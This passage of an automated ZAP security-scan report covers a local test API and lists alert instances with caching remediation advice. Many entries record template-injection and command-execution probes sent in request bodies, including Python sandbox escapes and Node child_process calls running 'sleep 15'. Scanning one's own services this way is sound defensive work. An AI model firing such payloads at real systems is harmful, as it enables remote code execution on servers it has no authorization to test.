  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("www.google.com:80/")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("www.google.com:80/search?q=ZAP")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj 3537*5813 zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj#set($x=3681*6802)${x}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj#{6617*2282}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj${8520*9431}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj<%=7918*6630%>zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj<p th:text=\"${3937*4436}\"></p>zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj{#3720*6211}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj{3763*8253}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj{@5967*4713}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj{@math key=\"3838\" method=\"multiply\" operand=\"4156\"/}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj{{54960|add:79670}}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj{{6022*9825}}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj{{=8253*4818}}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("zj{{print \"5708\" \"2547\"}}zj")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("{system(\"sleep 15\")}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/ ()("John Doe")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``


Instances: 283

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4

### [ Non-Storable Content ](https://www.zaproxy.org/docs/alerts/10049/)



##### Informational (Medium)

### Description

The response contents are not storable by caching components such as proxy servers. If the response does not contain sensitive, personal or user-specific information, it may benefit from being stored and cached, to improve performance.

* URL: http://naive-api:8000/api/v1/projects/project_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `DELETE `
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `DELETE `
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects%3Fkeyword=ZAP&dept_id=&lab_id=&course_id=&created_after=&created_before=&artifact_type=
  * Node Name: `http://naive-api:8000/api/v1/projects (artifact_type,course_id,created_after,created_before,dept_id,keyword,lab_id)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id ()({title,description,members:[{}],units:[{}]})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `PUT `
  * Other Info: ``

Instances: Systemic


### Solution

The content may be marked as storable by ensuring that the following conditions are satisfied:
The request method must be understood by the cache and defined as being cacheable ("GET", "HEAD", and "POST" are currently defined as cacheable)
The response status code must be understood by the cache (one of the 1XX, 2XX, 3XX, 4XX, or 5XX response classes are generally understood)
The "no-store" cache directive must not appear in the request or response header fields
For caching by "shared" caches such as "proxy" caches, the "private" response directive must not appear in the response
For caching by "shared" caches such as "proxy" caches, the "Authorization" header field must not appear in the request, unless the response explicitly allows it (using one of the "must-revalidate", "public", or "s-maxage" Cache-Control response directives)
In addition to the conditions above, at least one of the following conditions must also be satisfied by the response:
It must contain an "Expires" header field
It must contain a "max-age" response directive
For "shared" caches such as "proxy" caches, it must contain a "s-maxage" response directive
It must contain a "Cache Control Extension" that allows it to be cached
It must have a status code that is defined as cacheable by default (200, 203, 204, 206, 300, 301, 404, 405, 410, 414, 501).

### Reference


* [ https://datatracker.ietf.org/doc/html/rfc7234 ](https://datatracker.ietf.org/doc/html/rfc7234)
* [ https://datatracker.ietf.org/doc/html/rfc7231 ](https://datatracker.ietf.org/doc/html/rfc7231)
* [ https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html ](https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html)


#### CWE Id: [ 524 ](https://cwe.mitre.org/data/definitions/524.html)


#### WASC Id: 13

#### Source ID: 3

### [ Storable and Cacheable Content ](https://www.zaproxy.org/docs/alerts/10049/)



##### Informational (Medium)

### Description

The response contents are storable by caching components such as proxy servers, and may be retrieved directly from the cache, rather than from the origin server by the caching servers, in response to similar requests from other users. If the response data is sensitive, personal or user-specific, this may result in sensitive information being leaked. In some cases, this may even result in a user gaining complete control of the session of another user, depending on the configuration of the caching components in use in their environment. This is primarily an issue where "shared" caching servers such as "proxy" caches are configured on the local network. This configuration is typically found in corporate or educational environments, for instance.

* URL: http://naive-api:8000/api/v1/projects/project_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: ``
  * Other Info: `In the absence of an explicitly specified caching lifetime directive in the response, a liberal lifetime heuristic of 1 year was assumed. This is permitted by rfc7234.`
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: ``
  * Other Info: `In the absence of an explicitly specified caching lifetime directive in the response, a liberal lifetime heuristic of 1 year was assumed. This is permitted by rfc7234.`
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: ``
  * Other Info: `In the absence of an explicitly specified caching lifetime directive in the response, a liberal lifetime heuristic of 1 year was assumed. This is permitted by rfc7234.`
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/download
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/download`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: ``
  * Other Info: `In the absence of an explicitly specified caching lifetime directive in the response, a liberal lifetime heuristic of 1 year was assumed. This is permitted by rfc7234.`
* URL: http://naive-api:8000/healthz
  * Node Name: `http://naive-api:8000/healthz`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: ``
  * Other Info: `In the absence of an explicitly specified caching lifetime directive in the response, a liberal lifetime heuristic of 1 year was assumed. This is permitted by rfc7234.`

Instances: Systemic


### Solution

Validate that the response does not contain sensitive, personal or user-specific information. If it does, consider the use of the following HTTP response headers, to limit, or prevent the content being stored and retrieved from the cache by another user:
Cache-Control: no-cache, no-store, must-revalidate, private
Pragma: no-cache
Expires: 0
This configuration directs both HTTP 1.0 and HTTP 1.1 compliant caching servers to not store the response, and to not retrieve the response (without validation) from the cache, in response to a similar request.

### Reference


* [ https://datatracker.ietf.org/doc/html/rfc7234 ](https://datatracker.ietf.org/doc/html/rfc7234)
* [ https://datatracker.ietf.org/doc/html/rfc7231 ](https://datatracker.ietf.org/doc/html/rfc7231)
* [ https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html ](https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html)


#### CWE Id: [ 524 ](https://cwe.mitre.org/data/definitions/524.html)


#### WASC Id: 13

#### Source ID: 3


